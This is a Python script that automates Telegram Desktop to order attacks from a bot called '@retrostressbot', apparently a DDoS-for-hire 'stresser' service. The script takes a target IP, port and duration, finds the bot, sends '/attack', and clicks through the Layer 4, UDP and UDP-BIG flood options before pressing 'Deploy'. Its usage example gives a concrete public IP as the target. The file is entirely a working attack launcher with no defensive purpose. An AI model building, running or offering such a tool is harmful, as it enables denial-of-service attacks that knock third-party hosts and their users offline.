#!/usr/bin/env python3
"""
Telegram Desktop Attack Automation for @retrostressbot
Usage: python bg.py <IP> <PORT> <DURATION>
"""

import sys
import time
import subprocess
import os
import uiautomation as auto

# ========== CONFIGURATION ==========
BOT_USERNAME = "@retrostressbot"

def find_telegram_exe():
    possible_paths = [
        r"C:\Users\Administrator\AppData\Roaming\Telegram.exe",
        r"C:\Users\Administrator\AppData\Roaming\Telegram Desktop\Telegram.exe",
        os.path.expandvars(r"%USERPROFILE%\AppData\Roaming\Telegram.exe"),
        os.path.expandvars(r"%USERPROFILE%\AppData\Roaming\Telegram Desktop\Telegram.exe"),
        r"C:\Program Files\Telegram Desktop\Telegram.exe"
    ]
    for path in possible_paths:
        if os.path.exists(path):
            return path
    return None

TELEGRAM_PATH = find_telegram_exe()
if not TELEGRAM_PATH:
    print("❌ Telegram.exe not found. Please install Telegram Desktop.")
    sys.exit(1)

def get_telegram_window():
    """Find Telegram window by name (partial) or class."""
    # Try by exact name and class
    window = auto.WindowControl(Name="Telegram", ClassName="TgMainWindow", searchDepth=1)
    if window.Exists(maxSearchSeconds=2):
        return window
    # Try by partial name
    windows = auto.GetRootControl().GetChildren()
    for w in windows:
        if w.ControlType == auto.ControlType.WindowControl:
            if "Telegram" in w.Name:
                return w
    return None

def open_telegram():
    """Launch Telegram if not running, return window control."""
    window = get_telegram_window()
    if window:
        print("[+] Telegram already running, focusing window.")
        window.SetActive()
        return window
    
    print(f"[+] Launching Telegram from {TELEGRAM_PATH}")
    subprocess.Popen([TELEGRAM_PATH])
    
    # Wait for window to appear (max 20 seconds)
    for i in range(20):
        time.sleep(1)
        window = get_telegram_window()
        if window:
            window.SetActive()
            print("[+] Telegram window found")
            return window
        if i == 5:
            print("   Still waiting for Telegram to start...")
    print("❌ Could not find Telegram window after 20 seconds.")
    return None

def wait_for_chat_focus():
    """Wait for message input to be ready."""
    for i in range(10):
        msg_input = auto.EditControl(searchDepth=4)
        if msg_input.Exists():
            msg_input.Click()
            return True
        time.sleep(1)
    return False

def search_bot(window, bot_name):
    """Search for the bot using Ctrl+F, type name, press Enter."""
    print(f"[+] Searching for {bot_name}...")
    window.SendKeys("^f")
    time.sleep(1.5)
    window.SendKeys(bot_name)
    time.sleep(1)
    window.SendKeys("{ENTER}")
    time.sleep(2)
    print("   ✓ Search sent")
    return True

def click_button_by_text(button_text, timeout=5):
    start = time.time()
    while time.time() - start < timeout:
        btn = auto.ButtonControl(Name=button_text, searchDepth=4)
        if btn.Exists():
            btn.Click()
            print(f"   ✓ Clicked '{button_text}'")
            time.sleep(0.5)
            return True
        # Try partial match
        all_btns = auto.ButtonControl(searchDepth=4)
        if all_btns.Exists():
            for btn in all_btns.GetChildren():
                if btn.Name and button_text.lower() in btn.Name.lower():
                    btn.Click()
                    print(f"   ✓ Clicked '{btn.Name}'")
                    time.sleep(0.5)
                    return True
        time.sleep(0.3)
    print(f"   ⚠️ Button '{button_text}' not found")
    return False

def send_text_input(text):
    msg_input = auto.EditControl(searchDepth=4)
    if not msg_input.Exists():
        msg_input = auto.TextControl(searchDepth=4)
    msg_input.Click()
    time.sleep(0.3)
    msg_input.SendKeys(text)
    time.sleep(0.5)
    msg_input.SendKeys("{ENTER}")
    time.sleep(1.5)

def send_attack(ip, port, duration):
    print("[+] Sending /attack...")
    send_text_input("/attack")
    time.sleep(3)

    click_button_by_text("Layer 4")
    time.sleep(2)
    click_button_by_text("UDP")
    time.sleep(2)
    click_button_by_text("UDP-BIG")
    time.sleep(2)
    send_text_input(ip)
    send_text_input(port)
    send_text_input(duration)
    time.sleep(2)
    click_button_by_text("1x")
    time.sleep(2)
    click_button_by_text("Deploy")
    print("\n✅ Attack command sent!\n")

def main():
    if len(sys.argv) != 4:
        print("Usage: python bg.py <IP> <PORT> <DURATION>")
        print("Example: python bg.py 20.235.92.205 12544 120")
        sys.exit(1)

    ip, port, duration = sys.argv[1], sys.argv[2], sys.argv[3]
    print(f"[+] Target: {ip}:{port} for {duration} seconds")
    
    window = open_telegram()
    if not window:
        print("❌ Could not open Telegram. Exiting.")
        sys.exit(1)
    
    if not wait_for_chat_focus():
        print("⚠️ Message input not ready, continuing anyway...")
    
    if not search_bot(window, BOT_USERNAME):
        print("❌ Failed to search for bot. Exiting.")
        sys.exit(1)
    
    send_attack(ip, port, duration)
    print("[+] Attack complete.")

if __name__ == "__main__":
    main()